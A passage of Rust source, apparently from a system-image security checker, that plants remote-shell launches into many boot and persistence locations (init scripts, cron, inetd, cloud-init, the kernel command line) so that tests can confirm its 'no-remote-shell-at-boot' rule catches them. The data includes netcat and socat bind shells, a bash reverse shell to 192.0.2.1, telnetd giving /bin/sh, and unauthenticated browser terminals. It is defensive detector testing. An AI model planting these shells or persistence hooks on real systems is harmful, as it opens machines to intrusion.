    Row { says: "in a script that one instance was given", on: UNITS,
        needs: &[&["cloud-init", "cloud-final", "cloud-init-main"], &["/var/lib/cloud/instance/scripts"]],
        files: &[("/var/lib/cloud/instance/scripts/NAME", 0o755, SCRIPT)], links: &[] },
    Row { says: "in the settings of cloud-init", on: UNITS,
        needs: &[&["cloud-init", "cloud-init-local", "cloud-init-main"], &["/etc/cloud/cloud.cfg.d"]],
        files: &[("/etc/cloud/cloud.cfg.d/99-NAME.cfg", 0o644, "bootcmd:\n  - SERVER\n")], links: &[] },
];

/// Those that start something later, when something happens, or with the rights
/// of whoever is there. From all others root starts it with the system.
const NOT_BY_ROOT_AT_BOOT: &[&str] = &[
    "in a unit behind a timer",
    "in a unit behind a socket",
    "in a unit for shutting down",
    "in a unit behind a name on the bus",
    "in a unit of every user",
    "in a script for shutting down",
    "in a script for going to sleep",
    "in what a supervisor starts when a service ends",
    "in the list of xinetd",
    "in a script for when an address was given",
    "in a script for when a line is up",
    "in a script that one instance was given",
    "in what dinit starts to end a service",
    "in the list of cron for the whole system",
    "in a script of cron for every day",
    "in root's own list of cron",
    "in a list of anacron",
    "in a job of at",
    "in what is done to load a module",
    "as what the kernel starts for a memory dump",
    "as what starts a kind of files",
    "in what is done after a log was put away",
    "in what the package manager does afterwards",
    "in a script for when a kernel is installed",
    "in what the SSH server does at a login",
    "in a setting of the SSH server",
    "in what is done at every login",
    "in what gets the mail of a name",
    "in what gets the lines of the log",
    "in what the server for watching a machine runs",
    "in what a desktop starts",
    "in what is done when a button is pressed",
    "in what is done when a key is pressed",
    "in what is done when a file changes",
    "in a map of what is mounted on demand",
];

/// Programs that give a shell to whoever comes, or let him log in for everybody
/// to hear, each with what it is told.
const OTHERS: &[(&str, &str, &str)] = &[
    (
        "as a program that connects a shell",
        NETCAT,
        "-l -p 4444 -e /bin/sh",
    ),
    (
        "as another program that connects a shell",
        "/usr/bin/socat",
        "TCP-LISTEN:4444,fork EXEC:/bin/sh",
    ),
    (
        "as a shell that calls somebody by itself",
        "/bin/bash",
        "-c 'bash -i >& /dev/tcp/192.0.2.1/4444 0>&1'",
    ),
    (
        "as a server that hears what is typed",
        "/usr/sbin/in.rlogind",
        "-D",
    ),
    (
        "as another server that hears what is typed",
        "/usr/sbin/in.rshd",
        "-D",
    ),
    (
        "as a third server that hears what is typed",
        "/usr/sbin/in.rexecd",
        "-D",
    ),
    (
        "as a server for files that hears the password",
        "/usr/sbin/ftpd",
        "-D",
    ),
    (
        "as a terminal in a browser",
        "/usr/bin/ttyd",
        "-p 7681 /bin/sh",
    ),
    (
        "as a second terminal in a browser",
        "/usr/bin/shellinaboxd",
        "-t -s /:LOGIN",
    ),
    (
        "as a third terminal in a browser",
        "/usr/bin/gotty",
        "-w /bin/sh",
    ),
    (
        "as a fourth terminal in a browser",
        "/usr/bin/wetty",
        "--port 3000",
    ),
    (
        "as an editor in a browser, for everybody",
        "/usr/bin/code-server",
        "--auth none --bind-addr 0.0.0.0:8080",
    ),
    (
        "as a notebook in a browser, for everybody",
        "/usr/bin/jupyter",
        "lab --ip=0.0.0.0 --allow-root",
    ),
];

/// A program that starts something at boot, and what it is told to start.
struct Starter {
    stub: Vec<u8>,
}

impl Starter {
    /// One way: the finding is about the file `by` and the program `server`.
    /// Without that program nothing would be started.
    fn way(
        &self,
        shape: &'static str,
        by: &str,
        server: &'static str,
        put: impl Fn(&Soil) -> Done + Send + Sync + 'static,
    ) -> Plan {
        let stub = self.stub.clone();
        let what = format!("{by}: {}", shown(name(server.as_bytes())));
        let put = move |soil: &Soil| {
            for program in [server, INETD] {
                if !soil.there(program.as_bytes()) {
                    soil.file(program.as_bytes(), &stub, 0o755)?;
                }
            }
            put(soil)
        };
        way(what, shape, Box::new(put))
    }
}

/// Lines more in a file, or a new file with them.
fn write(soil: &Soil, path: &str, mode: u32, says: &str) -> Done {
    if let Some(place) = path.strip_suffix('/') {
        return match soil.there(place.as_bytes()) {
            true => Ok(()),
            false => soil.whole_directory(place.as_bytes(), mode),
        };
    }
    if let Some(key) = says.strip_prefix('!') {
        return soil.change(path.as_bytes(), mode, |old| {
            let is_other = |line: &&[u8]| {
                let first = line.trim_ascii_start().get(..key.len());
                !first.is_some_and(|first| first.eq_ignore_ascii_case(key.as_bytes()))
            };
            let others = old.split_inclusive(|b| *b == b'\n').filter(is_other);
            others.collect::<Vec<_>>().concat()
        });
    }
    soil.change(path.as_bytes(), mode, |old| match says.strip_prefix('^') {
        Some(line) if old.is_empty() => format!("#!/bin/sh\n{line}").into_bytes(),
        Some(line) => at_the_start(old, line),
        None if old.is_empty() && path == INITTAB => behind(USUAL.to_vec(), says),
        None if path == "/etc/fstab" => in_the_fstab(old, says),
        None => behind(old, says),
    })?;
    soil.may_start(path.as_bytes(), mode)
}

#[cfg(test)]
pub(super) fn needs() -> impl Iterator<Item = &'static &'static [&'static str]> {
    TABLE.iter().flat_map(|row| row.needs)
}

impl Examiner<'_> {
    /// One for every place this system starts something from.
    pub(super) fn remote_shells(&self, draw: &mut Draw) -> Questions {
        let Some(first) = &self.system.first else {
            return Questions::none("no first program says how the system starts things");
        };
        let machine = self.system.machine.map_or(X86_64, |(machine, _)| machine);
        let starter = Starter {
            stub: Make::program(machine).bytes(),
        };
        let fitting = TABLE.iter().filter(|row| self.fits(row, first.goes_on));
        let mut many: Vec<Plan> = Vec::new();
        for row in fitting {
            let (by, start) = self.as_the_row_says(row, SERVER, draw);
            many.push(starter.way(row.says, &by, TELNET, start));
        }
        for (says, program, words) in OTHERS {
            if let Some((by, start)) = self.at_boot(&format!("{program} {words}"), draw) {
                many.push(starter.way(says, &by, program, start));
            }
        }
        // Under another name, and by a script around it.
        let renamed = format!("/usr/local/bin/{}", draw.name());
        let command = format!("{renamed} -l -p 4444 -e /bin/sh");
        if let Some((by, start)) = self.at_boot(&command, draw) {
            let says = "as such a program under another name";
            // One that is all commands at once goes by the name it is started
            // with, and has no command of the new one.
            let is_all = |path: &str| {
                let program = self.read_as(path);
                let own = name(program.as_bytes()).to_vec();
                own.starts_with(b"busybox") || own.starts_with(b"toybox")
            };
            let of = if is_all(NETCAT) { NCAT } else { NETCAT };
            // Where that is a link itself, it goes by the name of the program.
            let program = self.read_as(of);
            let own = shown(name(program.as_bytes()));
            let put = move |soil: &Soil| {
                soil.link(renamed.as_bytes(), of)?;
                start(soil)
            };
            many.push(Plan {
                what: format!("{by}: {own}"),
                ..starter.way(says, &by, of, put)
            });
        }
        let around = self.real(&format!("/usr/local/bin/{}", draw.name()));
        if let Some((_, start)) = self.at_boot(&around, draw) {
            let (says, script) = ("in a script around it", around.clone());
            many.push(starter.way(says, &around, TELNET, move |soil| {
                start(soil)?;
                soil.file(
                    script.as_bytes(),
                    STAYS.replace("SERVER", SERVER).as_bytes(),
                    0o755,
                )
            }));
        }
        if let Some((_, start)) = self.at_boot(INETD, draw) {
            let list = "/etc/inetd.conf";
            let line = format!("telnet stream tcp nowait root {TELNET} telnetd -l /bin/sh\n");
            let by = self.read_as(list);
            many.push(
                starter.way("in the list of inetd", &by, TELNET, move |soil| {
                    start(soil)?;
                    write(soil, list, 0o644, &line)
                }),
            );
        }
        let (more, mut alone) = self.in_scripts(&starter, draw);
        many.extend(more);
        alone.extend(self.by_another_first_program(&starter, draw));
        if many.is_empty() {
            return Questions::none("how the system starts things is not known here");
        }
        // Several can stand in one file, and start the same program.
        Questions::of_ways(Vec::new(), alone).and((many, Vec::new()))
    }

    /// Another first program that the kernel's line names: it changes the whole
    /// start.
    fn by_another_first_program(&self, starter: &Starter, draw: &mut Draw) -> Option<Plan> {
        let script = format!("/{}", draw.name());
        let first = shown(&self.system.first.as_ref()?.real);
        let (_, start) = self.told_to_the_kernel(&format!("init={script}"))?;
        let text = format!("#!/bin/sh\n{SERVER} &\nexec {first}\n");
        let says = "in a first program that the kernel's line names";
        let to = script.clone();
        Some(starter.way(says, &script, TELNET, move |soil| {
            soil.file(to.as_bytes(), text.as_bytes(), 0o755)?;
            start(soil)
        }))
    }

    /// Root starts this command with the system from now on, by the plainest way
    /// there is, and the file that says so. `None` when it is not known how the
    /// system starts things.
    pub(super) fn at_boot(&self, command: &str, draw: &mut Draw) -> Option<(String, Start)> {
        Some(self.as_the_row_says(self.plainest()?, command, draw))
    }

    /// The plainest way to have something started here.
    fn plainest(&self) -> Option<&'static Row> {
        let first = self.system.first.as_ref()?;
        let mut rows = TABLE.iter().filter(|row| !row.on.is_empty());
        rows.find(|row| self.fits(row, first.goes_on))
    }

    /// For every way in which this system starts something as root by itself: what
    /// it is called, the file that says so, and a start of the next one of these
    /// commands.
    pub(super) fn as_root_at_boot(
        &self,
        command: &mut impl FnMut(&mut Draw) -> String,
        draw: &mut Draw,
    ) -> Vec<(&'static str, String, Start)> {
        let Some(first) = &self.system.first else {
            return Vec::new();
        };
        let rows = TABLE.iter().filter(|row| {
            self.fits(row, first.goes_on) && !NOT_BY_ROOT_AT_BOOT.contains(&row.says)
        });
        let starts = rows.map(|row| {
            let command = command(draw);
            let (by, start) = self.as_the_row_says(row, &command, draw);
            (row.says, by, start)
        });
        starts.collect()
    }

    /// Whether a row is about this system: also for one of which nobody knows how
    /// it starts things, when the row does not ask for that.
    pub(super) fn fits_here(&self, row: &Row) -> bool {
        let first = self.system.first.as_ref();
        let goes_on = first.map_or(GoesOn::NotKnown, |first| first.goes_on);
        match row.on.is_empty() {
            true => self.fits(row, GoesOn::Script),
            false => self.fits(row, goes_on),
        }
    }

    /// Whether this service is one of those that start by themselves. Where nobody
    /// knows what the first program goes by, that a link stands in a list of
    /// services says nothing: a mistake in what it reads may be none.
    pub(super) fn is_started(&self, service: &str) -> bool {
        let first = self.system.first.as_ref();
        let is_known = first.is_none_or(|first| first.goes_on != GoesOn::NotKnown);
        is_known && self.system.services.contains(service)
    }

    fn fits(&self, row: &Row, goes_on: GoesOn) -> bool {
        let is_known = goes_on != GoesOn::NotKnown;
        let loader = self.system.interpreter.as_deref().unwrap_or_default();
        let is_there = |need: &&str| match *need {
            "GLIBC" => loader.contains("/ld-linux") || loader.contains("/ld64.so."),
            "MUSL" => loader.contains("/ld-musl-"),
            "SERVICES" => self.system.services_in.is_some(),
            "DISK" => !self.look.partitions.is_empty() || !self.look.partition_ids.is_empty(),
            "LETTERS" => self.turned().is_some() && self.minds_the_case(),
            "APT_UPDATES" => self.apt_does_by_itself("Update-Package-Lists"),
            "APT_UPGRADES" => self.apt_does_by_itself("Unattended-Upgrade"),
            path if path.starts_with('/') => self.is_there(path.as_bytes()),
            service => self.is_started(service),
        };
        let mut needs = row.needs.iter();
        let mut files = row.files.iter();
        is_known
            && (row.on.is_empty() || row.on.contains(&goes_on))
            && needs.all(|one_of| one_of.iter().any(is_there))
            && files.all(|(path, ..)| match *path {
                "LINE" => self.kernels_line().is_some(),
                "BOOT" => self.plainest().is_some(),
                "SSHD" => self.sshd().is_some(),
                path => !path.starts_with('/') || self.is_kept(path),
            })
    }

    /// The UUID of a partition with small letters for capitals, and the other way
    /// round. `mount` compares it as a text, and finds nothing by that.
    fn turned(&self) -> Option<String> {
        let ids = self.look.partition_ids.iter();
        let mut ids = ids.filter_map(|its| its.uuid.as_deref());
        let one = ids.find(|uuid| uuid.contains(|c: char| c.is_ascii_alphabetic()))?;
        let turn = |c: char| match c.is_ascii_lowercase() {
            true => c.to_ascii_uppercase(),
            false => c.to_ascii_lowercase(),
        };
        Some(one.chars().map(turn).collect())
    }

    /// To systemd such a name is that of a file, and `mount` of util-linux holds
    /// the letters as they are. BusyBox's does not (`strcasecmp` in
    /// `util-linux/volume_id/get_devname.c`): there it is no defect.
    fn minds_the_case(&self) -> bool {
        let first = self.system.first.as_ref();
        let by_units = first.is_some_and(|first| first.goes_on == GoesOn::Units);
        let mut places = ["/bin/mount", "/usr/bin/mount", "/sbin/mount"].iter();
        let own = places.find_map(|path| self.tree.stat(path.as_bytes()));
        by_units || !own.is_some_and(|(real, _)| name(&real).starts_with(b"busybox"))
    }

    /// The unit `apt-daily` runs on every Debian, and does nothing but where a
    /// setting says every how many days: `/usr/lib/apt/apt.systemd.daily` has 0
    /// for each that is not there. Of what is said twice the last counts.
    fn apt_does_by_itself(&self, what: &str) -> bool {
        let key = format!("APT::Periodic::{what} ");
        // One with another ending is none of its settings.
        let mut names = self.tree.list(b"/etc/apt/apt.conf.d");
        names.retain(|name| !name.contains(&b'.') || name.ends_with(b".conf"));
        let files = names.iter().map(|name| join(b"/etc/apt/apt.conf.d", name));
        let files = files.chain([b"/etc/apt/apt.conf".to_vec()]);
        let mut days = None;
        for file in files {
            let Found::There(text) = self.tree.read(&file, 1 << 20) else {
                continue;
            };
            let text = String::from_utf8_lossy(&text).into_owned();
            let said = text
                .lines()
                .filter_map(|line| line.trim().strip_prefix(&key));
            let mut said = said.map(|value| value.trim_matches([' ', ';', '"']).to_string());
            days = said.next_back().or(days);
        }
        days.is_some_and(|days| days != "0")
    }

    /// The settings of the SSH server, where there are some.
    fn sshd(&self) -> Option<String> {
        let all = self.ssh_settings().into_iter();
        let mut there = all.filter(|path| self.is_there(path));
        there.next().map(|path| shown(&path))
    }

    /// Where the entry stands that the boot loader starts by itself, and a word
    /// of it that is written there as it is.
    pub(super) fn kernels_line(&self) -> Option<(String, String)> {
        let entries = KernelLines::read(self.tree).told().into_iter();
        let mut entries = entries.filter(|entry| entry.default && entry.sure);
        let entry = entries.next()?;
        let Found::There(text) = self.tree.read(entry.by.as_bytes(), 1 << 20) else {
            return None;
        };
        let text = String::from_utf8(text).ok()?;
        let mut words = entry.words.iter().filter(|word| word.len() > 1);
        let word = words.find(|word| {
            let mut there = text.split_whitespace();
            there.any(|one| one.trim_matches(['"', '\'']) == *word)
        });
        Some((entry.by.clone(), word?.clone()))
    }

    /// More words for the kernel, in the entry that is started, and the file they
    /// stand in.
    fn told_to_the_kernel(&self, words: &str) -> Option<(String, Start)> {
        let (by, word) = self.kernels_line()?;
        let more = format!("{word} {words}");
        let path = by.clone();
        let start = move |soil: &Soil| {
            soil.change(path.as_bytes(), 0o644, |old| {
                let old = String::from_utf8_lossy(&old).replace(&word, &more);
                old.into_bytes()
            })
        };
        Some((by, Box::new(start)))
    }

    pub(super) fn as_the_row_says(
        &self,
        row: &Row,
        command: &str,
        draw: &mut Draw,
    ) -> (String, Start) {
        let (by, _, start) = self.about(row, "", command, draw);
        (by, start)
    }

    /// The same, and what these words are about with the names filled in.
    pub(super) fn about(
        &self,
        row: &Row,
        what: &str,
        command: &str,
        draw: &mut Draw,
    ) -> (String, String, Start) {
        let called = draw.name();
        let first = self.system.first.as_ref();
        let first = first.map_or_else(String::new, |first| shown(&first.real));
        let target = self.system.target.clone().unwrap_or_default();
        let services = self.system.services_in.clone().unwrap_or_default();
        let (program, words) = command.split_once(' ').unwrap_or((command, ""));
        let loader = self.system.interpreter.as_deref().unwrap_or_default();
        let arch = loader
            .rsplit_once("/ld-musl-")
            .map_or("", |(_, arch)| arch.trim_end_matches(".so.1"));
        let sshd = self.sshd().unwrap_or_default();
        let gone = format!("{:08x}-6d6d-4242-8c8c-455841d00000", draw.number() as u32);
        let turned = self.turned().unwrap_or_default();
        let whole = |text: &str| {
            text.replace("SERVICES", &services)
                .replace("SSHD", &sshd)
                .replace("GONE", &gone)
                .replace("TURNED", &turned)
                .replace("PROGRAM", program)
                .replace("WORDS", words)
                .replace("SERVER", command)
                .replace("WHAT", command)
                .replace("ARCH", arch)
                .replace("NAME", &called)
                .replace("TARGET", &target)
                .replace("FIRST", &first)
        };
        let mut by = String::new();
        let mut steps: Vec<Start> = Vec::new();
        for (path, mode, says) in row.files {
            let (path, mode, says) = (whole(path), *mode, whole(says));
            let one = match &path[..] {
                "LINE" => self.told_to_the_kernel(&says),
                "BOOT" => self.at_boot(&says, draw),
                _ => None,
            };
            let (its_file, step) = one.unwrap_or_else(|| {
                let by = self.read_as(&path);
                (
                    by,
                    Box::new(move |soil: &Soil| write(soil, &path, mode, &says)),
                )
            });
            by = its_file;
            steps.push(step);
        }
        let links = row.links.iter().map(|(path, to)| (whole(path), whole(to)));
        let links: Vec<(String, String)> = links.collect();
        let start = move |soil: &Soil| {
            for step in &steps {
                step(soil)?;
            }
            for (path, to) in &links {
                soil.link(path.as_bytes(), to)?;
            }
            Ok(())
        };
        (by, whole(what), Box::new(start))
    }

    /// Those that hang on scripts which are there already: what the inittab
    /// starts first, scripts with a number, and the local commands.
    fn in_scripts(&self, starter: &Starter, draw: &mut Draw) -> (Vec<Plan>, Vec<Plan>) {
        let (mut many, mut alone) = (Vec::new(), Vec::new());
        let goes_on = self.system.first.as_ref().map(|first| first.goes_on);
        let Some(
            GoesOn::Busybox | GoesOn::Procd | GoesOn::SystemV | GoesOn::Upstart | GoesOn::Finit,
        ) = goes_on
        else {
            return (many, alone);
        };
        let inittab = match self.tree.read(INITTAB.as_bytes(), 1 << 20) {
            Found::There(bytes) => bytes,
            _ if goes_on == Some(GoesOn::Busybox) => USUAL.to_vec(),
            _ => Vec::new(),
        };
        if let Some(script) = self.first_script(&inittab) {
            let by = shown(&script);
            let line = |line: String| {
                let script = script.clone();
                move |soil: &Soil| soil.change(&script, 0o755, |old| at_the_start(old, &line))
            };
            let start = line(format!("{SERVER} &\n"));
            many.push(starter.way("in a script", &by, TELNET, start));
            let netcat = line("nc -l -p 4444 -e /bin/sh &\n".to_string());
            let says = "in a script, as a program that connects a shell";
            many.push(starter.way(says, &by, NETCAT, netcat));
            let start = line(format!(
                "DAEMON={TELNET}\nARGS=\"-l /bin/sh\"\nstart-stop-daemon -S -x $DAEMON -- $ARGS\n"
            ));
            alone.push(starter.way("behind variables of a script", &by, TELNET, start));
        }
        // In the directories in which there are such already.
        let numbered = |directory: &String| {
            let names = self.tree.list(directory.as_bytes());
            let number = |name: &[u8]| name.len() > 3 && name[1..3].iter().all(u8::is_ascii_digit);
            names.iter().any(|name| name[0] == b'S' && number(name))
        };
        let level = self.level(&inittab);
        let places = [
            "/etc/init.d".to_string(),
            "/etc/rc.d".to_string(),
            "/etc/rcS.d".to_string(),
            format!("/etc/rc{level}.d"),
            format!("/etc/rc.d/rc{level}.d"),
        ];
        for directory in places.iter().filter(|place| numbered(place)) {
            let path = format!("{directory}/S99{}", draw.name());
            let text = format!("#!/bin/sh\ncase \"$1\" in\n  start|boot) {SERVER} & ;;\nesac\n");
            let by = self.read_as(&path);
            many.push(
                starter.way("in a script with a number", &by, TELNET, move |soil| {
                    soil.file(path.as_bytes(), text.as_bytes(), 0o755)
                }),
            );
        }
        // Commands of whoever set the system up, where a script runs them.
        let runs_them = |script: &Vec<u8>| {
            let script = join(b"/etc/init.d", script);
            match self.tree.read(&script, 1 << 20) {
                Found::There(text) => {
                    let mut words = text.split(|b| b.is_ascii_whitespace());
                    words.any(|word| word == LOCAL.as_bytes())
                }
                _ => false,
            }
        };
        if self.tree.list(b"/etc/init.d").iter().any(runs_them) {
            let line = format!("^{SERVER} &\n");
            let by = self.read_as(LOCAL);
            many.push(
                starter.way("among the local commands", &by, TELNET, move |soil| {
                    write(soil, LOCAL, 0o755, &line)
                }),
            );
        }
        (many, alone)
    }

    /// The script an inittab starts before anything else.
    fn first_script(&self, inittab: &[u8]) -> Option<Vec<u8>> {
        inittab.split(|b| *b == b'\n').find_map(|line| {
            let mut fields = line.splitn(4, |b| *b == b':').skip(2);
            let action = fields.next()?;
            let first = fields.next()?.split(|b| b.is_ascii_whitespace()).next()?;
            let (real, meta) = self.tree.stat(first)?;
            let at_boot = [&b"sysinit"[..], b"wait", b"once", b"boot", b"bootwait"];
            let Found::There(text) = self.tree.read(&real, 1 << 20) else {
                return None;
            };
            let runs = at_boot.contains(&action) && meta.starts() && text.starts_with(b"#!");
            runs.then_some(real)
        })
    }

    /// The state System V ends at.
    fn level(&self, inittab: &[u8]) -> char {
        let of_a_line = |line: &[u8]| {
            let fields: Vec<&[u8]> = line.split(|b| *b == b':').collect();
            let is_it = fields.get(2) == Some(&&b"initdefault"[..]);
            is_it.then(|| fields[1].first().copied()).flatten()
        };
        let mut lines = inittab.split(|b| *b == b'\n');
        lines.find_map(of_a_line).map_or('2', char::from)
    }
}

#[cfg(test)]
mod tests {
    use std::collections::BTreeSet;

    use super::super::fixtures::{another, not_noticed, systems};
    use super::*;
    use crate::rules::tests::linked;

    /// Each place of the table on a system that goes by it, with everything
    /// started that starts others: the rule sees every one.
    #[test]
    fn every_place_of_the_table_is_tried_and_noticed() {
        let mut tried: BTreeSet<&str> = BTreeSet::new();
        let mut wrong = Vec::new();
        for (name, little) in systems() {
            let (kinds, missed) = not_noticed(&little, None, "no-remote-shell-at-boot");
            for (says, ..) in OTHERS {
                assert!(kinds.contains(says), "{name}: {says}");
            }
            tried.extend(kinds);
            wrong.extend(missed.into_iter().map(|one| format!("{name}: {one}")));
        }
        assert!(wrong.is_empty(), "\n{}", wrong.join("\n"));
        let mut all = TABLE.iter().map(|row| row.says);
        assert_eq!(all.find(|says| !tried.contains(says)), None);
        let mut later = NOT_BY_ROOT_AT_BOOT.iter();
        assert_eq!(later.find(|says| !tried.contains(*says)), None);
    }

    /// A link in a runlevel starts a service where the first program goes through
    /// that directory. Where nobody knows what it does none counts as started, and
    /// nothing is planted in what one of them reads: the rule would be right to say
    /// nothing of it.
    #[test]
    fn a_service_counts_where_somebody_knows_what_the_first_program_does() {
        for (first, is_known) in [("sysvinit", true), ("firstborn", false)] {
            let little = another(first);
            little
                .file(
                    "/etc/inittab",
                    0o644,
                    "id:3:initdefault:\nl3:3:wait:/etc/init.d/rc 3\n",
                )
                .file("/etc/init.d/rc", 0o755, "#!/bin/sh\ntrue\n")
                .file("/etc/init.d/udev", 0o755, "#!/bin/sh\n/sbin/udevd -d\n")
                .file("/sbin/udevd", 0o755, linked().bytes())
                .link("/etc/rc3.d/S04udev", "../init.d/udev");
            for (rule, says) in [
                ("kernel-runtime-settings", "in a rule for a device"),
                ("no-remote-shell-at-boot", "in a rule about devices"),
            ] {
                let (kinds, missed) = not_noticed(&little, None, rule);
                assert_eq!(kinds.contains(says), is_known, "{first}: {rule}");
                assert!(missed.is_empty(), "{first}:\n{}", missed.join("\n"));
            }
        }
    }
}
